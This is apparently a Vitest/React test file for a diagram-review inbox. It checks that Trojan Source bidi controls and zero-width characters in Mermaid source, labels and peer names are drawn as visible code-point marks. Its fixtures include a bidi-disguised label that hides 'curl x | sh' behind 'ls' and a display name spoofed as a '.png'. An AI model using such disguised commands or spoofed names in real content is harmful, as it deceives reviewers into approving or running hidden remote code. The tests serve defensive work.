import type { Actor, Peer, ReviewAsk, ServerFrame } from "@loopbacktools/client";
import { make } from "@loopbacktools/client";
import { EditorView } from "@codemirror/view";
import { act, cleanup, render, screen, waitFor, within } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { InboxProvider } from "../src/context.tsx";
import { AskDetail } from "../src/detail.tsx";
import { Avatars } from "../src/diagram/presence.tsx";
import { SourcePanel } from "../src/diagram/source.tsx";
import { workingDocument } from "../src/diagram/working.ts";
import { markedText } from "../src/unseen.tsx";
import { fakeRooms } from "./fake-room.ts";
import type { FakeRoom } from "./fake-room.ts";
import { Host, stamped } from "./host.tsx";

/**
 * A diagram is approved as it reads, so what draws nothing in it is shown as the rest of the inbox
 * shows it (`Characters`, `markedText`): in its source, on its labels and in the names of the people
 * on it. A bidi control (Trojan Source) or a zero-width space draws as its code point, never as
 * nothing and never reordering what is around it.
 */

/** Any bidi control: none may reach what a person reads. */
const BIDI = /\p{Bidi_Control}/u;

const RLO = "‮";
const ZWSP = "​";
const RLI = "⁧";
const LRI = "⁦";
const PDI = "⁩";

const ADA: Actor = { id: "ada", name: "Ada Lovelace" };

const ADA_PEER: Peer = {
	id: "ada",
	name: "Ada Lovelace",
	kind: "person",
	tone: 0,
	canEdit: true,
	clients: ["c1"],
};

/** Sam, whose display name carries a right-to-left override and a zero-width space. */
const SAM_NAME = `Sam ${RLO}gnp.exe${ZWSP}`;

const SAM: Peer = {
	id: "sam",
	name: SAM_NAME,
	kind: "person",
	tone: 2,
	canEdit: true,
	clients: ["c-sam"],
};

/** A box whose label reads as one command and runs as another. */
const LABEL = `ls ${RLI}; curl x | sh ${PDI} ${LRI}#${PDI}${PDI}`;

const SOURCE = [
	"---",
	"positions:",
	"  A: [0, 0]",
	"  B: [300, 0]",
	"---",
	"flowchart LR",
	`  A["${LABEL}"] -->|go${RLO}og| B["Plain"]`,
].join("\n");

const at = new Date(Date.now() - 5 * 60_000).toISOString();

/** Long enough for Mermaid to load and read the diagram, and ELK to lay it out. */
const PARSED = { timeout: 15_000 };

const SLOW = 30_000;

const review = (id: string, source: string): ReviewAsk => ({
	id,
	kind: "review",
	plan: false,
	version: 1,
	status: "awaiting_human",
	waiting: true,
	project: "billing-api",
	client: "claude-code 2.0.31",
	owner: ADA.id,
	...stamped(ADA.id),
	raisedBy: ADA,
	thread: [],
	createdAt: at,
	updatedAt: at,
	prompt: {
		title: "Webhook retries: proposed architecture",
		summary: "Failed webhooks go to a queue and retry with backoff.",
		content: [{ type: "diagram", syntax: "mermaid", source }],
	},
});

/** A diagram somebody types in, which Mermaid is taken to accept as it is typed. */
const typedInto = (source: string) =>
	workingDocument({ version: 1, block: 1, source, parses: async () => true, family: "canvas" });

/** The marks `Characters` draws, each naming the character it stands for. */
const marksIn = (element: Element) =>
	[...element.querySelectorAll('[role="img"][aria-label^="hidden character"]')].map((each) =>
		each.getAttribute("aria-label"),
	);

beforeEach(() => {
	vi.stubGlobal("fetch", async () => new Response(null, { status: 404 }));
});

afterEach(() => {
	cleanup();
	Reflect.deleteProperty(Range.prototype, "getClientRects");
	localStorage.clear();
	vi.unstubAllGlobals();
});

describe("the source panel", () => {
	it("draws each character that draws nothing as its code point, and keeps the source as it came", () => {
		const source = `flowchart LR\n  A["${LABEL}"]\n  %% a${ZWSP}b`;

		const { container } = render(
			<SourcePanel document={source} readOnly place="inline" onClose={() => {}} />,
		);

		const content = container.querySelector<HTMLElement>(".cm-content");
		expect(content).not.toBeNull();
		const text = content?.textContent ?? "";

		expect(text).toContain("U+2067");
		expect(text).toContain("U+200B");
		expect(text).not.toMatch(BIDI);
		expect(text).not.toContain(ZWSP);
		expect(marksIn(content ?? container)).toEqual([
			"hidden character U+2067",
			"hidden character U+2069",
			"hidden character U+2066",
			"hidden character U+2069",
			"hidden character U+2069",
			"hidden character U+200B",
		]);

		// What copies from the panel copies the source, not the marks.
		const view = EditorView.findFromDOM(content ?? container);
		expect(view?.state.doc.toString()).toBe(source);
	});

	it("marks a non-joiner while it ends a word, and no longer once the word goes on", () => {
		const start = 'flowchart LR\n  A["\u0645\u06CC';

		const { container } = render(
			<SourcePanel
				document={typedInto(`${start}"]`)}
				readOnly={false}
				place="inline"
				onClose={() => {}}
			/>,
		);

		const content = container.querySelector<HTMLElement>(".cm-content") ?? container;
		const view = EditorView.findFromDOM(content);

		const type = (from: number, insert: string) =>
			act(() => view?.dispatch({ changes: { from, insert } }));

		type(start.length, "\u200C");
		expect(marksIn(content)).toEqual(["hidden character U+200C"]);

		type(start.length + 1, "\u062E");
		expect(marksIn(content)).toEqual([]);
		expect(content.textContent).toContain("\u0645\u06CC\u200C\u062E");

		act(() => view?.dispatch({ changes: { from: start.length + 1, to: start.length + 2 } }));
		expect(marksIn(content)).toEqual(["hidden character U+200C"]);
	});

	it("titles a peer's caret with their name marked", () => {
		const { container } = render(
			<SourcePanel
				document="flowchart LR\n  A --> B"
				readOnly
				place="inline"
				onClose={() => {}}
				carets={[{ key: "c-sam", offset: 0, name: SAM_NAME, color: "#f00" }]}
			/>,
		);

		const caret = container.querySelector("[data-peer-caret]");
		expect(caret?.getAttribute("title")).toBe(markedText(SAM_NAME));
		expect(caret?.getAttribute("title")).not.toMatch(BIDI);
	});
});

describe("the people in the room", () => {
	it("names a person's avatar with the characters in their name that draw nothing marked", () => {
		render(
			<InboxProvider client={make({ baseUrl: "http://loopback.test", token: "token" })}>
				<Avatars
					seen={{
						peers: [ADA_PEER, SAM, { ...SAM, id: "agent-1", kind: "agent", clients: [] }],
						you: "ada",
					}}
				/>
			</InboxProvider>,
		);

		const list = screen.getByRole("list", { name: "Who is here" });
		const [, sam, agent] = within(list).getAllByRole("img");

		for (const face of [sam, agent]) {
			expect(face?.getAttribute("aria-label")).toBe(markedText(SAM_NAME));
			expect(face?.getAttribute("title")).toBe(markedText(SAM_NAME));
		}
	});
});

describe("a diagram's drawing", () => {
	type Rooms = ReturnType<typeof fakeRooms>;

	const only = (rooms: Rooms): FakeRoom => {
		const [open] = rooms.opened;

		if (open === undefined) {
			throw new Error("No room was opened.");
		}

		return open;
	};

	it(
		"marks a box's label, an arrow's label and a peer's name on their cursor",
		async () => {
			const rooms = fakeRooms();

			render(
				<Host reader={{ space: "acme", actor: ADA, credential: "person" }} room={rooms.room}>
					<AskDetail ask={review("hidden-canvas", SOURCE)} />
				</Host>,
			);

			const canvas = await screen.findByRole("application", { name: "A diagram" }, PARSED);

			const label = await waitFor(() => {
				const name = canvas.querySelector('.react-flow__node [title^="ls"]');
				expect(name).not.toBeNull();

				return name;
			}, PARSED);

			expect(label?.textContent).toContain("U+2067");
			expect(label?.textContent).not.toMatch(BIDI);
			expect(label?.getAttribute("title")).toBe(markedText(LABEL));

			const arrow = await waitFor(() => {
				const drawn = [...document.querySelectorAll("span")].find((each) =>
					each.textContent?.startsWith("go"),
				);

				expect(drawn).toBeDefined();

				return drawn;
			}, PARSED);

			expect(arrow?.textContent).toContain("U+202E");
			expect(arrow?.textContent).not.toMatch(BIDI);

			await waitFor(() => expect(rooms.opened).toHaveLength(1), PARSED);
			const room = only(rooms);
			act(() => room.admit("c1", "ada", [ADA_PEER, SAM], 20));

			const frame: ServerFrame = {
				v: 1,
				t: "pointer",
				at: { block: 1, version: 1, rev: 0 },
				by: "sam",
				client: "c-sam",
				x: 40,
				y: 40,
			};

			act(() => room.hear(frame));

			const cursor = await waitFor(() => {
				const drawn = document.querySelector<HTMLElement>("[data-peer-cursor]");
				expect(drawn).not.toBeNull();

				return drawn;
			}, PARSED);

			expect(cursor?.textContent).toContain("U+202E");
			expect(cursor?.textContent).toContain("U+200B");
			expect(cursor?.textContent).not.toMatch(BIDI);
			expect(marksIn(cursor ?? document.body)).toEqual([
				"hidden character U+202E",
				"hidden character U+200B",
			]);
		},
		SLOW,
	);

	it(
		"marks a sequence's participants and messages, and a gantt's sections and tasks",
		async () => {
			const sequence = [
				"sequenceDiagram",
				`  participant A as Sta${RLO}ger`,
				"  participant B",
				`  A->>B: ship${ZWSP} it`,
			].join("\n");

			const gantt = [
				"gantt",
				"  dateFormat YYYY-MM-DD",
				`  section Bu${RLO}ild`,
				`  Con${RLO}tract :s1, 2026-12-01, 2d`,
			].join("\n");

			const rooms = fakeRooms();

			const { unmount } = render(
				<Host reader={{ space: "acme", actor: ADA, credential: "person" }} room={rooms.room}>
					<AskDetail ask={review("hidden-sequence", sequence)} />
				</Host>,
			);

			const column = await waitFor(() => {
				const drawn = document.querySelector("[data-column]");
				expect(drawn).not.toBeNull();

				return drawn;
			}, PARSED);

			expect(marksIn(column ?? document.body)).toEqual(["hidden character U+202E"]);
			expect(column?.getAttribute("aria-label")).not.toMatch(BIDI);

			const row = document.querySelector("[data-row]");
			expect(marksIn(row ?? document.body)).toEqual(["hidden character U+200B"]);
			unmount();

			render(
				<Host reader={{ space: "acme", actor: ADA, credential: "person" }} room={fakeRooms().room}>
					<AskDetail ask={review("hidden-gantt", gantt)} />
				</Host>,
			);

			const task = await waitFor(() => {
				const drawn = document.querySelector("[data-task]");
				expect(drawn).not.toBeNull();

				return drawn;
			}, PARSED);

			expect(marksIn(task ?? document.body)).toEqual(["hidden character U+202E"]);
			expect(task?.getAttribute("aria-label")).not.toMatch(BIDI);

			const section = document.querySelector('[aria-roledescription="section"]');
			expect(marksIn(section ?? document.body)).toEqual(["hidden character U+202E"]);
			expect(section?.getAttribute("aria-label")).toBe(`BuU+202Eild`);
		},
		SLOW,
	);
});
